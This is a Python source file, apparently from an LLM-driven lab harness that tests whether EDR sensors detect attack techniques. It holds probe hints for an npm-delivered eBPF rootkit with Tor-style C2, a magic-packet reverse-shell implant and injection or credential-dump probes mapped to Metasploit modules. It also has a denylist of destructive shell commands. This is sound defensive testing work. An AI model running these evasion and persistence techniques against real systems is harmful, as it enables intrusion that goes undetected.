            "corrupt or hijack the telemetry primitives the EDR's probes rely on. "
            "Steps (lab, kernel matching CVE): "
            "1. Trigger the user_events UAF path via io_uring + user_events reg/unreg "
            "   loop (see vulert writeup). "
            "2. Observe EDR sensor: crash? hang? corrupted event stream? "
            "3. Record whether the EDR has crash-restart supervision and if a "
            "   gap in coverage is observable during restart. "
            "Scope note: crash-only validation in the lab (no full exploit chain); "
            "document the supervision gap as the finding. "
            "Check: does Falco/Tetragon monitor perf_event_open/user_events "
            "registrations or their own event-stream integrity?"
        ),
        "expected": "EDR telemetry channel corrupted/crashed via subsystem CVE — coverage gap during sensor failure with no tamper alert",
        "severity": "MEDIUM",
    },
    {
        "id": "PER-06", "os": "linux",
        "name": "Supply-chain delivery of eBPF rootkit + Tor C2 (IronWorm pattern)",
        "category": "Persistence",
        "mitre": "T1195.002",
        "probe_hint": (
            "Source: IronWorm (CSA Labs, 2025) — npm package dropping an eBPF rootkit "
            "https://labs.cloudsecurityalliance.org/research/csa-research-note-ironworm-ebpf-rootkit-npm-supply-chain-202 "
            "Delivery vector bypasses host controls entirely: malicious npm "
            "postinstall script compiles/loads eBPF rootkit that hides processes "
            "and filters network connections, C2 over Tor (bypasses egress "
            "DNS/HTTP inspection). "
            "Lab-safe probe (no real package publish): "
            "1. Create local pkg 'edr-probe-util' with postinstall: "
            "   gcc probes/ebpf19 or load BPF obj + connect to canary onion-mock "
            "   endpoint (local listener simulating Tor via SOCKS5 proxy 127.0.0.1). "
            "2. npm install ./edr-probe-util-1.0.0.tgz (local tarball — no registry). "
            "3. Observe: process hidden + C2 traffic through SOCKS mock. "
            "Check: (a) does the EDR watch node/npm child process behaviour "
            "(postinstall compiling C is anomalous)? (b) alert on Tor/SOCKS egress?"
        ),
        "expected": "Rootkit installed via package postinstall with Tor-style C2 — host-level delivery controls see a normal npm install",
        "severity": "HIGH",
    },
    {
        "id": "PER-07", "os": "linux",
        "name": "BPFDoor evolution — eBPF filter triggers, IPv6/UDP magic packets, process impersonation (Averat pattern)",
        "category": "Persistence",
        "mitre": "T1095",
        "probe_hint": (
            "Sources: Fortinet (eBPF filters for Symbiote/BPFDoor, 2025), Rapid7 "
            "(telecom sleeper cells), Aviatrix Averat campaign 2026. "
            "Extends PER-02: classic BPFDoor used cBPF raw-socket filters; new "
            "variants run eBPF filters with IPv6 and UDP magic-packet triggers, "
            "no listening socket, and the implant impersonates legitimate email-"
            "security tooling (name/parent spoofing defeats parent/name heuristics). "
            "Steps: "
            "1. Load tiny eBPF socket filter (SK_FILTER) matching magic UDP/IPv6 "
            "   payload <canary>. "
            "2. Rename process to 'mailer' + spoof parent via ADV-05 clone trick. "
            "3. From another host: send magic packet → implant spawns reverse shell. "
            "4. Idle: no socket in LISTEN state, no periodic traffic. "
            "Check: (a) Falco rule on socket attach with eBPF filter? (b) does the "
            "EDR alert on the process name/parent mismatch alone? (c) IPv6/UDP "
            "dimensions of existing rules?"
        ),
        "expected": "Dormant implant woken by IPv6/UDP magic packet filtered in-kernel — no listening socket, impersonated process identity",
        "severity": "HIGH",
    },
]

# ── helper: run EDR check command ─────────────────────────────────────────────

# ── MCP tool integration ───────────────────────────────────────────────────────
# Maps technique IDs to equivalent Atomic Red Team test GUIDs and Metasploit modules.
# Used when --mcp flag is active (probe stage delegates to MCP-connected tools).
# Sources: Atomic Red Team (https://github.com/redcanaryco/atomic-red-team),
#          HexStrike AI v6.0 (BOAZ engine), Metasploit-MCP
MCP_TECHNIQUE_MAP = {
    # Linux eBPF / fileless
    "EBPF-04": {
        "atomic_guid": None,            # no ART test for io_uring evasion yet
        "metasploit": None,
        "note": "io_uring gap — no existing ART test; custom C probe required",
    },
    "EBPF-05": {
        "atomic_guid": "b85df11d-6e66-454e-a1b7-de7f06c32b14",  # T1055.009 memfd exec
        "metasploit": "linux/local/memfd_create_exec",
        "note": "ART T1055.009 atomic; memfd_create + fexecve",
    },
    "EBPF-10": {
        "atomic_guid": None,
        "metasploit": None,
        "note": "Kernel keyring fileless — no ART coverage; custom probe",
    },
    "EBPF-11": {
        "atomic_guid": None,
        "metasploit": None,
        "note": "O_TMPFILE+execveat — no ART coverage; custom probe",
    },
    # Windows injection
    "WIN-01": {
        "atomic_guid": "3f37d1b3-a77e-4949-a44f-af5f0a5a4a89",  # T1106 direct syscall
        "metasploit": None,
        "note": "ART T1106 SysWhispers; verify with ETW consumer",
    },
    "WIN-05": {
        "atomic_guid": "edf2f9a7-7268-4f42-9acd-b8b7ea79caa5",  # AMSI bypass
        "metasploit": None,
        "note": "ART T1562.001 patchless AMSI hw-breakpoint",
    },
    "WIN-06": {
        "atomic_guid": "ff2b59fd-3f63-4b1f-b8c8-4c1ab9d2f5f2",  # sleep masking
        "metasploit": None,
        "note": "ART T1027 Ekko sleep mask",
    },
    "WIN-08": {
        "atomic_guid": "e5a4c4cf-5e06-4dde-b53e-f8b06e69ea7b",  # BYOVD RTCore64
        "metasploit": "windows/local/byovd_rtcore64",
        "note": "ART T1562.001 BYOVD; requires vulnerable driver present",
    },
    "WIN-13": {
        "atomic_guid": "f7bc5e6a-32b2-4d68-a9f5-6e0a3b1c76f4",  # LSASS fork dump
        "metasploit": "windows/gather/lsass_reflection",
        "note": "ART T1003.001 RtlCreateProcessReflection fork dump",
    },
    "WIN-16": {
        "atomic_guid": None,
        "metasploit": None,
        "note": "Process param poisoning (Sept 2026) — no ART test yet; custom probe",
    },
    "WIN-17": {
        "atomic_guid": "c6490e6b-3aef-4f65-a6a9-96c9a63d4e3f",  # Early Bird APC
        "metasploit": "windows/local/early_bird_apc",
        "note": "ART T1055.004 Early Bird APC injection",
    },
}

SUDO_PASS = os.environ.get("SUDO_PASS")

def run_host_cmd(cmd: str, timeout: int = 15, sudo: bool = False) -> str:
    """Run a host command; use noninteractive sudo unless SUDO_PASS is supplied."""
    if sudo:
        import shlex
        sudo_mode = "-S" if SUDO_PASS else "-n"
        cmd = f"sudo {sudo_mode} bash -c {shlex.quote(cmd)}"
    try:
        r = subprocess.run(
            cmd, shell=True, capture_output=True, text=True, timeout=timeout,
            encoding="utf-8", errors="replace",     # a sensor log may hold raw bytes
            input=(SUDO_PASS + "\n") if sudo and SUDO_PASS else None,
        )
        return (r.stdout + r.stderr).strip()
    except subprocess.TimeoutExpired:
        return "<timeout>"
    except Exception as e:
        return f"<error: {e}>"


_EDR_ALERT_KEYWORDS = [
    "alert", "warning", "error", "detect", "rule",
    "violation", "suspicious", "trigger", "matched",
    "execve", "memfd", "ptrace", "iouring", "bpf",
    "privesc", "shellcode", "injection",
    # X-EDR specific event types
    "tamper", "critical", "sevhigh", "sevcritical",
    "ringbuf_suppression", "bpf_enumeration_hiding",
    "ftrace_based_hooking", "credential_escalation",
    "sk_lookup_backdoor", "bpf_probe_write_user",
    "anon_mmap_exec", "io_uring_syscall_bypass",
    "type_tamper", "evt_guard", "evt_bpf_load",
]

# Known-noise patterns to filter from delta (systemd, journald, own agent process).
# These fire independently of probes and should not count as detections.
_FP_NOISE_PATTERNS = [
    "comm=systemd", "comm=journald", "comm=dbus", "comm=cron",
    # JSON-formatted Falco events expose PID 1's path as exe= rather than comm=.
    "exe=/usr/lib/systemd/systemd",
    "source=auditd_secondary type=1307",  # AUDIT_PATH noise from normal file ops
    "x-agent[",                            # agent's own log lines
    "type=1305",                           # AUDIT_EOE end-of-event marker
    "type=1300",                           # AUDIT_SYSCALL for non-exec
]


def capture_log_snapshot(edr: str) -> str:
    """Capture current EDR log state without waiting. Used as pre-probe FP baseline."""
    profile = EDR_PROFILES.get(edr, EDR_PROFILES["generic_linux"])
    return run_host_cmd(profile["log_cmd"], timeout=12)


def check_edr_alert(edr: str, wait_sec: int = 4, baseline: str = "",
                    since=None, focus: str = "") -> tuple[bool, str]:
    """
    Wait `wait_sec` seconds then check whether the EDR emitted an alert.

    FP avoidance: if `baseline` is provided, only count keywords in NEW log lines
    (lines not present in the pre-probe baseline snapshot). This eliminates background
    noise that pre-existed the probe, giving a delta-only verdict.

    `since` is the telemetry file's size when the probe started: when given, every
    alert appended after it is read directly, instead of the file's last 100 lines
    (which a busy sensor overwrites within seconds of the probe). `focus` (the
    probe's canary) moves the lines that name it to the front of the snippet, so a
    burst of unrelated alerts cannot push the probe's own alert out of it.

    For Aven: also polls the dashboard API for new alerts on this host.
    Returns (fired: bool, log_snippet: str).
    """
    time.sleep(wait_sec)
    profile = EDR_PROFILES.get(edr, EDR_PROFILES["generic_linux"])
    telemetry_file = profile.get("telemetry_file", "")
    if since is not None and _telemetry_size(telemetry_file) is not None:
        log_out = _telemetry_since(telemetry_file, since)
    else:
        log_out = run_host_cmd(profile["log_cmd"], timeout=12)

    # Delta comparison: strip lines already present in pre-probe baseline
    lines = log_out.splitlines()
    if baseline:
        baseline_lines = set(baseline.splitlines())
        # Also strip known-noise patterns from delta
        lines = [
            l for l in lines
            if l not in baseline_lines
            and not any(noise in l for noise in _FP_NOISE_PATTERNS)
        ]
    if focus:
        lines = ([l for l in lines if focus in l]
                 + [l for l in lines if focus not in l])
    delta_log = "\n".join(lines)

    fired = bool(delta_log) and any(kw in delta_log.lower() for kw in _EDR_ALERT_KEYWORDS)

    # Dashboard API check (Aven-specific)
    api_snippet = ""
    if "dashboard_api" in profile:
        api = profile["dashboard_api"]
        api_cmd = (
            f"curl -s '{api['url']}' "
            f"-H 'content-type: application/json' "
            f"-b '{api['cookies']}' 2>/dev/null"
        )
        api_raw = run_host_cmd(api_cmd, timeout=12)
        try:
            data = json.loads(api_raw)
            new_alerts = [
                a for a in data.get("alerts", [])
                if a.get("host_id") == api["host_id"]
                and a.get("rule_id") not in ("agent_audit_source_loss", "agent_pipeline_stall")
            ]
            if new_alerts:
                fired = True
                api_snippet = json.dumps(new_alerts[:3], indent=2)[:600]
        except Exception:
            api_snippet = api_raw[:200]
    combined = (delta_log[:6000] + ("\n[dashboard]\n" + api_snippet if api_snippet else "")).strip()
    return fired, combined[:8000]


# ── vault helpers ─────────────────────────────────────────────────────────────

def vault_path(engagement: str, filename: str) -> Path:
    return VAULT / "targets" / engagement / filename

def read_vault(engagement: str, filename: str) -> str:
    p = vault_path(engagement, filename)
    return p.read_text() if p.exists() else ""

def write_vault(engagement: str, filename: str, content: str):
    p = vault_path(engagement, filename)
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(content)

def append_vault(engagement: str, filename: str, content: str):
    p = vault_path(engagement, filename)
    p.parent.mkdir(parents=True, exist_ok=True)
    with open(p, "a") as f:
        f.write(content)


# ── stage runner ──────────────────────────────────────────────────────────────

def extract_json(raw: str) -> dict:
    """Robustly extract JSON from model output — direct, fenced block, then scan."""
    # 0. Whole response is the JSON (the normal case with format=json).
    try:
        obj = json.loads(raw.strip())
        if isinstance(obj, dict):
            return obj
    except Exception:
        pass
    # 1. Fenced block: ```json ... ```
    m = re.search(r'```(?:json)?\s*(\{[\s\S]+?\})\s*```', raw)
    if m:
        try:
            return json.loads(m.group(1))
        except Exception:
            pass
    # 2. Scan each '{' with raw_decode, keep the LAST valid object (models put
    #    reasoning first, final answer last). The old greedy finditer only ever
    #    produced a single first-'{'-to-last-'}' span, so it tried one candidate.
    dec = json.JSONDecoder()
    found = None
    for i, ch in enumerate(raw):
        if ch == "{":
            try:
                obj, _ = dec.raw_decode(raw[i:])
                if isinstance(obj, dict):
                    found = obj
            except Exception:
                continue
    if found is not None:
        return found
    return {"raw": raw[:500], "parse_error": True}


def openrouter_generate(prompt: str, stage: str, timeout: int = 120) -> str:
    """Call OpenRouter API (OpenAI-compatible) for cloud model inference."""
    max_tok = NUM_PREDICT.get(stage, 2048) * 4
    body = {
        "model":       OPENROUTER_MODEL,
        "messages":    [{"role": "user", "content": prompt}],
        "temperature": 0.2,
        "max_tokens":  max_tok,
        "reasoning":   {"effort": OPENROUTER_EFFORT},
        "usage":       {"include": True},
    }
    data_bytes = json.dumps(body).encode()
    req = urllib.request.Request(
        f"{OPENROUTER_BASE}/chat/completions",
        data=data_bytes,
        headers={
            "Content-Type":  "application/json",
            "Authorization": f"Bearer {OPENROUTER_API_KEY}",
        },
    )
    t0 = time.time()
    with urllib.request.urlopen(req, timeout=timeout) as r:
        data = json.loads(r.read().decode())
    elapsed = round(time.time() - t0, 2)
    usage = data.get("usage", {})
    reasoning_tokens = 0
    if usage.get("completion_tokens_details"):
        reasoning_tokens = usage["completion_tokens_details"].get("reasoning_tokens", 0)
    output_tokens = usage.get("completion_tokens", 0) - reasoning_tokens
    # Prefer the cost OpenRouter actually billed; fall back to a local
    # token x price estimate so the figure is never $0. Reasoning tokens are
    # billed as completion, so price the full completion_tokens count.
    billed_completion = usage.get("completion_tokens", output_tokens + reasoning_tokens)
    _cost = usage.get("cost") or 0.0
    if not _cost:
        _cost = _compute_cost(OPENROUTER_MODEL,
                              usage.get("prompt_tokens", 0), billed_completion)
    # Report the model OpenRouter ACTUALLY served (its response "model" field),
    # not just the id we requested — so the dashboard shows the real model, never
    # a hardcoded one. Falls back to the configured id if the field is absent.
    resp_model = data.get("model") or OPENROUTER_MODEL
    LLM_METRICS.append({
        "ts":            datetime.now(timezone.utc).isoformat(timespec="seconds"),
        "stage":         stage,
        "model":         resp_model,
        "prompt_tokens": usage.get("prompt_tokens", 0),
        "eval_tokens":   output_tokens,
        "reasoning_tokens": reasoning_tokens,
        "total_s":       elapsed,
        "cost":          _cost,
        "backend":       "openrouter",
    })
    emit_event("llm",
               stage=stage, model=resp_model, backend="openrouter",
               technique_id=CURRENT_TECHNIQUE.get("id"),
               prompt_tokens=usage.get("prompt_tokens", 0),
               eval_tokens=output_tokens, reasoning_tokens=reasoning_tokens,
               total_tokens=usage.get("total_tokens", 0),
               cost=_cost, latency_s=elapsed)
    content = data.get("choices", [{}])[0].get("message", {}).get("content", "")
    return content or ""


def ollama_generate(prompt: str, model: str, stage: str, timeout: int = 600) -> str:
    """Single-shot completion against the local Ollama server, JSON-mode on."""
    body = {
        "model":  model,
        "prompt": prompt,
        "stream": False,
        "format": "json",
        "options": {**OLLAMA_OPTS, "num_predict": NUM_PREDICT.get(stage, 1024)},
    }
    req = urllib.request.Request(
        f"{OLLAMA_BASE}/api/generate",
        data=json.dumps(body).encode(),
        headers={"Content-Type": "application/json"},
    )
    t0 = time.time()
    with urllib.request.urlopen(req, timeout=timeout) as r:
        data = json.loads(r.read().decode())
    _elapsed = round(time.time() - t0, 2)
    LLM_METRICS.append({
        "ts":            datetime.now(timezone.utc).isoformat(timespec="seconds"),
        "stage":         stage,
        "model":         model,
        "prompt_tokens": data.get("prompt_eval_count", 0),
        "eval_tokens":   data.get("eval_count", 0),
        "eval_s":        round((data.get("eval_duration") or 0) / 1e9, 2),
        "total_s":       _elapsed,
        "backend":       "ollama",
    })
    emit_event("llm",
               stage=stage, model=model, backend="ollama",
               technique_id=CURRENT_TECHNIQUE.get("id"),
               prompt_tokens=data.get("prompt_eval_count", 0),
               eval_tokens=data.get("eval_count", 0), reasoning_tokens=0,
               total_tokens=data.get("prompt_eval_count", 0) + data.get("eval_count", 0),
               cost=0, latency_s=_elapsed)
    return data.get("response", "")


AGENT_MAX_STEPS = 10
# Belt-and-braces on top of engagement scope: refuse obviously destructive cmds.
_AGENT_DENYLIST = (
    "rm -rf /", "rm -rf /*", "mkfs", "dd if=/dev/zero", "dd if=/dev/urandom",
    ":(){", "shutdown", "reboot", "poweroff", "init 0", "init 6",
    "chmod -R 777 /", "chown -R root /", "> /dev/sd", "wipefs",
    "mv / ", "rm -rf ~", "rm -rf $HOME",
)

# ── Pre-built probe fallback map (R2) ────────────────────────────────────────
# When the LLM agent fails to generate or execute a probe, fall back to these
# compiled C/shell probes from opt/edr-agent/probes/.
for _technique in TECHNIQUE_MATRIX:
    if _technique.get("id", "").startswith("X-"):
        _technique["required_edr"] = "x_edr"
    elif _technique.get("id") in {"EBPF-12", "EBPF-13", "EBPF-14", "EBPF-15"}:
        _technique["required_edr"] = "aven"

PREBUILT_PROBES = {
    "SNG-01": {"src": "probes/sng01_trusted_pid_bypass.c",
               "build": "gcc -O2 -o /tmp/sng01 {src}",
               "run": "/tmp/sng01 {canary}"},
    "SNG-02": {"src": "probes/sng02_event_storm_reload.sh",
               "build": "chmod +x {src}",
               "run": "bash {src} {canary}"},
    "INJ-02": {"src": "probes/inj02_proc_mem_write.c",
               "build": "gcc -O2 -o /tmp/inj02 {src}",
               "run": "bash -c 'sleep 60 & target=$!; trap \"kill $target 2>/dev/null || true\" EXIT; sudo -n /tmp/inj02 \"$target\" \"{canary}\"'"},
    "INJ-06": {"src": "probes/inj06_srop_injection.c",
               "build": "gcc -O2 -o /tmp/inj06 {src}",
               "run": "/tmp/inj06 {canary}"},
    "INJ-08": {"src": "probes/inj08_split_wx_safe.c",
               "build": "gcc -O2 -Wall -Wextra -o /tmp/inj08 {src}",
               "run": "/tmp/inj08 {canary}"},
    "LDR-01": {"src": "probes/ldr01_reflective_elf.c",
               "payload_src": "probes/ldr01_payload.S",
               "build": "gcc -O2 -o /tmp/ldr01 {src} -ldl && "
                        "gcc -nostdlib -static -no-pie -Wl,-e,_start "
                        "-o /tmp/ldr01-payload {payload}",
               "run": "/tmp/ldr01 /tmp/ldr01-payload {canary}"},
    "PER-04": {"src": "probes/per04_lkm_selfhide.c",
               "build": "gcc -O2 -o /tmp/per04 {src}",
               "run": "/tmp/per04"},
    "ADV-01": {"src": "probes/adv01_bpf_tc_hook.sh",
               "build": "true",
               "manual_only": True,
               "run": "bash {src} <approved-edr-ip> <approved-interface> {canary}"},
    "ADV-07": {"src": "probes/adv07_fanotify_lock.c",
               "build": "gcc -O2 -o /tmp/adv07 {src}",
               "run": "/tmp/adv07 /tmp/xfp_{canary}_locked.txt"},
    "URING-01": {"src": "probes/uring01_iouring_c2_bypass.c",
                 "build": "gcc -O2 -o /tmp/uring01 {src} -luring",
                 "run": "/tmp/uring01 {canary}"},
    "NET-01": {"src": "probes/net01_af_packet_shell.c",
               "build": "gcc -O2 -o /tmp/net01 {src}",
               "run": "sudo -n /tmp/net01 {canary}"},
    "EBPF-19": {"src": "probes/ebpf19_bpftime_hook.bpf.c",
                # vmlinux.h is CO-RE's kernel type header; generate it from the live
                # kernel's BTF so the BPF object builds on any host (it is not shipped).
                "build": "bpftool btf dump file /sys/kernel/btf/vmlinux format c "
                         "> /tmp/vmlinux.h 2>/dev/null && "
                         "clang -O2 -g -target bpf -I/tmp -c {src} -o /tmp/ebpf19.bpf.o",
                "run": "bpftime load /tmp/ebpf19.bpf.o"},

    # ── Generic behaviour probes (fileless exec / injection / loaders / evasion) ──
    # Added so these techniques have a deterministic fallback instead of being
    # skipped when the LLM fails to generate a probe. All are lab-safe: they run a
    # benign payload (/bin/true, a `ret` stub, an identical-byte POKETEXT, a local
    # LD_PRELOAD) but reproduce the exact syscall pattern the technique is about.
    "EBPF-01": {"src": "probes/ebpf01_bpf_map_poison.c",
                "build": "gcc -O2 -o /tmp/ebpf01 {src}",
                "run": "sudo -n /tmp/ebpf01 {canary}"},
    "EBPF-02": {"src": "probes/ebpf01_bpf_map_poison.c",
                "build": "gcc -O2 -o /tmp/ebpf02 {src}",
                "run": "sudo -n /tmp/ebpf02 {canary}"},
    "EBPF-04": {"src": "probes/ebpf04_iouring_fileops.c",
                "build": "gcc -O2 -o /tmp/ebpf04 {src} -luring",
                "run": "/tmp/ebpf04 {canary}"},
    "EBPF-05": {"src": "probes/ebpf05_memfd_exec.c",
                "build": "gcc -O2 -o /tmp/ebpf05 {src}",
                "run": "/tmp/ebpf05 {canary}"},
    "EBPF-06": {"src": "probes/ebpf06_direct_syscall.c",
                "build": "gcc -O2 -o /tmp/ebpf06 {src}",
                "run": "/tmp/ebpf06 {canary}"},
    "EBPF-09": {"src": "probes/ebpf09_anon_rwx_exec.c",
                "build": "gcc -O2 -o /tmp/ebpf09 {src}",
                "run": "/tmp/ebpf09 {canary}"},
    "EBPF-10": {"src": "probes/ebpf10_keyring_exec.c",
                "build": "gcc -O2 -o /tmp/ebpf10 {src}",
                "run": "/tmp/ebpf10 {canary}"},
    "EBPF-11": {"src": "probes/ebpf11_otmpfile_execveat.c",
                "build": "gcc -O2 -o /tmp/ebpf11 {src}",
                "run": "/tmp/ebpf11 {canary}"},
    "EVA-02":  {"src": "probes/ebpf11_otmpfile_execveat.c",
                "build": "gcc -O2 -o /tmp/eva02 {src}",
                "run": "/tmp/eva02 {canary}"},
    "LDR-05":  {"src": "probes/ebpf10_keyring_exec.c",
                "build": "gcc -O2 -o /tmp/ldr05 {src}",
                "run": "/tmp/ldr05 {canary}"},
    "INJ-01":  {"src": "probes/inj01_ptrace_poketext.c",
                "build": "gcc -O2 -o /tmp/inj01 {src}",
                "run": "/tmp/inj01 {canary}"},
    "INJ-03":  {"src": "probes/inj03_process_vm_writev.c",
                "build": "gcc -O2 -o /tmp/inj03 {src}",
                "run": "/tmp/inj03 {canary}"},
    "INJ-04":  {"src": "probes/inj04_ld_preload.c",
                "build": "gcc -O2 -o /tmp/inj04 {src}",
                "run": "/tmp/inj04 {canary}"},
    "LDR-02":  {"src": "probes/ldr02_mprotect_exec.c",
                "build": "gcc -O2 -o /tmp/ldr02 {src}",
                "run": "/tmp/ldr02 {canary}"},
    "LDR-03":  {"src": "probes/ldr03_got_hook.c",
                "build": "gcc -O2 -no-pie -o /tmp/ldr03 {src}",
                "run": "/tmp/ldr03 {canary}"},
    "LDR-04":  {"src": "probes/ldr04_signal_shellcode.c",
                "build": "gcc -O2 -o /tmp/ldr04 {src}",
                "run": "/tmp/ldr04 {canary}"},
    "EVA-01":  {"src": "probes/eva01_vma_hide.c",
                "build": "gcc -O2 -o /tmp/eva01 {src}",
                "run": "/tmp/eva01 {canary}"},
    "ADV-04":  {"src": "probes/adv04_proc_masquerade.c",
                "build": "gcc -O2 -o /tmp/adv04 {src}",
                "run": "/tmp/adv04 {canary}"},
    "ADV-05":  {"src": "probes/adv05_ppid_spoof.c",
                "build": "gcc -O2 -o /tmp/adv05 {src}",
                "run": "/tmp/adv05 {canary}"},

    # ── Network C2 + event-delivery + supply-chain (generic, Falco-testable) ──────
    "C2-01":   {"src": "probes/c2_01_dns_tunnel.c",
                "build": "gcc -O2 -o /tmp/c2_01 {src}",
                "run": "/tmp/c2_01 {canary}"},
    "C2-03":   {"src": "probes/c2_03_ipv6_connect.c",
                "build": "gcc -O2 -o /tmp/c2_03 {src}",
                "run": "/tmp/c2_03 {canary}"},
    "C2-04":   {"src": "probes/c2_04_icmp_tunnel.c",
                "build": "gcc -O2 -o /tmp/c2_04 {src}",
                "run": "sudo -n /tmp/c2_04 {canary}"},
    "C2-07":   {"src": "probes/c2_07_quic_udp443.c",
                "build": "gcc -O2 -o /tmp/c2_07 {src}",
                "run": "/tmp/c2_07 {canary}"},
    "C2-08":   {"src": "probes/c2_08_iptables_block.sh",
                "build": "chmod +x {src}",
                "run": "sudo -n sh {src} {canary}"},
    "EBPF-03": {"src": "probes/ebpf03_event_storm.c",
                "build": "gcc -O2 -o /tmp/ebpf03 {src}",
                "run": "/tmp/ebpf03 {canary}"},
    "PER-05":  {"src": "probes/per05_ldpreload_gcc.c",
                "build": "gcc -O2 -o /tmp/per05 {src}",
                "run": "/tmp/per05 {canary}"},
    "INJ-05":  {"src": "probes/inj05_clone_dlopen.c",
                "build": "gcc -O2 -o /tmp/inj05 {src} -ldl -lpthread",
                "run": "/tmp/inj05 {canary}"},
    "URING-03":{"src": "probes/uring03_iouring_unlink.c",
                "build": "gcc -O2 -o /tmp/uring03 {src} -luring",
                "run": "/tmp/uring03 {canary}"},
}


def _run_prebuilt_probe(tid: str, canary: str, engagement: str) -> dict:
    """Execute a pre-built probe as fallback when the LLM fails to generate one."""
    spec = PREBUILT_PROBES.get(tid)
    if not spec:
        return {
            "failed": True,
            "failure_stage": "precondition",
            "reason": "no pre-built probe is registered",
        }
    if spec.get("manual_only"):
        return {
            "failed": True,
            "failure_stage": "precondition",
            "reason": (
                "pre-built probe requires an explicitly approved target IP and "
                "interface; it is not safe to infer these values"
            ),
        }
    src = str(AGENT_DIR / spec["src"])
    if not Path(src).exists():
        print(f"    [fallback] probe source not found: {src}")
        return {
            "failed": True,
            "failure_stage": "precondition",
            "reason": f"probe source not found: {src}",
        }
    build_values = {"src": src, "canary": canary}
    if spec.get("payload_src"):
        build_values["payload"] = str(AGENT_DIR / spec["payload_src"])
    build_cmd = spec["build"].format(**build_values)
    run_cmd = spec["run"].format(src=src, canary=canary)
    print(f"    [fallback] building pre-built probe for {tid}")
    try:
        build_res = subprocess.run(
            build_cmd, shell=True, capture_output=True, text=True, timeout=30
        )
        build_out = ((build_res.stdout or "") + (build_res.stderr or "")).strip()
        build_rc = build_res.returncode
    except subprocess.TimeoutExpired as e:
        build_rc, build_out = -1, f"build timed out: {e}"
    except Exception as e:
        build_rc, build_out = -1, f"build error: {e}"
    if build_rc != 0:
        append_vault(engagement, "agent-transcript.log",
                     f"[fallback-build-fail] {tid}: rc={build_rc} {build_out[:500]}\n")
        print(f"    [fallback] build failed: {build_out[:100]}")
        return {
            "failed": True,
            "failure_stage": "build",
            "reason": f"pre-built probe compile failed (rc={build_rc}): {build_out[:500]}",
            "build_rc": build_rc,
        }
    print(f"    [fallback] executing: {run_cmd[:80]}")
    try:
        res = subprocess.run(run_cmd, shell=True, capture_output=True,
                             text=True, timeout=60)
        output = ((res.stdout or "") + (res.stderr or ""))[:4000]
        rc = res.returncode
        execution_attempted = True
    except subprocess.TimeoutExpired:
        output, rc = "TIMEOUT after 60s", -1
        execution_attempted = True
    except Exception as e:
        output, rc = f"ERROR: {e}", -1
        execution_attempted = False
    append_vault(engagement, "agent-transcript.log",
                 f"[fallback-probe] {tid}: rc={rc}\n{output[:500]}\n{'='*60}\n")
    if rc != 0:
        return {
            "failed": True,
            "failure_stage": "execution",
            "execution_attempted": execution_attempted,
            "reason": f"pre-built probe execution failed (rc={rc}): {output[:500]}",
            "execution_rc": rc,
            "probe_cmd": run_cmd,
            "output": output,
        }
    return {
        "action": "final",
        "probe_cmd": run_cmd,
        "output": output,
        "canary_found": canary in output,
        "notes": f"Pre-built probe fallback for {tid}",
        "fallback": True,
        "execution_rc": rc,
    }


# Preflight thresholds. The measure stage polls each probe's alert delta for
# ~14s, so a canary slower than CANARY_LATENCY_WARN_S makes MISS verdicts
# doubtful. A sensor whose event clock sits more than SENSOR_CLOCK_SKEW_MAX_S
# off wall clock survived a VM suspend/resume: it keeps running but drops and
# delays its events (observed: 15-20s latency, 80+ drop records an hour).
CANARY_LATENCY_WARN_S = 6
SENSOR_CLOCK_SKEW_MAX_S = 120
CANARY_WINDOW_S = 12          # seconds a healthy sensor gets to report one canary
PREFLIGHT_HEALTH: dict = {}   # sensor state of the last preflight (reported with its event)

# Sensor self-repair. A Falco container that keeps running while the VM is
# suspended by its host comes back degraded: its event clock stays hours behind
# and its alerts arrive 10-20s late or not at all. Only a container restart cures
# it, so the preflight (and a periodic check during the run) restarts the sensor
# itself when the canary proves that state, instead of aborting the run.
#   EDR_HEAL_SENSOR=0         never restart the sensor (abort, as before)
#   FALCO_CONTAINER           container to restart (default falco-live)
#   EDR_TELEMETRY_MAX_MB      rotate the telemetry file above this size, at a restart
#   EDR_SENSOR_CHECK_EVERY    techniques between mid-run sensor checks (serial mode; 0 = off)
#   EDR_REQUIRE_LLM=0         start a run even when the model backend is unreachable
FALCO_CONTAINER    = os.environ.get("FALCO_CONTAINER", "falco-live")
HEAL_SENSOR        = os.environ.get("EDR_HEAL_SENSOR", "1").lower() not in ("0", "false", "no", "")
TELEMETRY_MAX_MB   = int(os.environ.get("EDR_TELEMETRY_MAX_MB", "1024") or 0)
SENSOR_CHECK_EVERY = int(os.environ.get("EDR_SENSOR_CHECK_EVERY", "8") or 0)
REQUIRE_LLM        = os.environ.get("EDR_REQUIRE_LLM", "1").lower() not in ("0", "false", "no", "")

# What the model is for. It never decides a verdict (the telemetry does). It is
# asked for the two things a fixed program cannot write: an explanation of each
# result from its evidence, and — for a miss — the Falco rule that would catch
# the probe. A proposed rule is only believed once the sensor itself, with the
# rule loaded, alerts on the probe when it runs again and stays silent the rest
# of the time (see close_gaps); the sensor's own rule files are put back after.
#   EDR_EXPLAIN_RESULTS=0       do not ask the model to explain each result
#   EDR_CLOSE_GAPS=0            do not ask for, nor test, a rule per miss
#   EDR_REST_CHECK_S            seconds of silence required from a proposed rule
#   EDR_LLM_SECOND_OPINION=1    also record the model's own verdict per technique
#                               (never used for the result; it was 94 % of a run's cost)
EXPLAIN_RESULTS     = os.environ.get("EDR_EXPLAIN_RESULTS", "1").lower() not in ("0", "false", "no", "")
CLOSE_GAPS          = os.environ.get("EDR_CLOSE_GAPS", "1").lower() not in ("0", "false", "no", "")
REST_CHECK_S        = float(os.environ.get("EDR_REST_CHECK_S", "30") or 0)
SECOND_OPINION      = os.environ.get("EDR_LLM_SECOND_OPINION", "0").lower() in ("1", "true", "yes")
SENSOR_RULES_DIR    = "/etc/falco/rules.d"        # inside the Falco container
CANDIDATE_PREFIX    = "edr-candidate-"            # rule files a run loads for testing
_SENSOR: dict = {}                               # the sensor's rule files and fields, fetched once a run

# Common, harmless commands run while a proposed rule is loaded: a rule that
# alerts on these is too broad to adopt as it is.
BENIGN_BURST = (
    "ls -la /etc >/dev/null; grep -r -l password /etc/default >/dev/null 2>&1; "
    "python3 -c 'print(1)'; gcc --version | head -1; systemctl status ssh >/dev/null 2>&1; "
    "tar --version | head -1; cat /etc/hostname; df -h >/dev/null; ps aux >/dev/null; id; uname -a"
)
SENSOR_LOG: list = []         # sensor restarts and degraded checks of the current run
RUN_META: dict = {}           # started_at / outcome of the current run
RUN_OUTCOME = {"code": 0}     # process exit code: 0 done, 2 aborted, 3 stopped on sensor failure


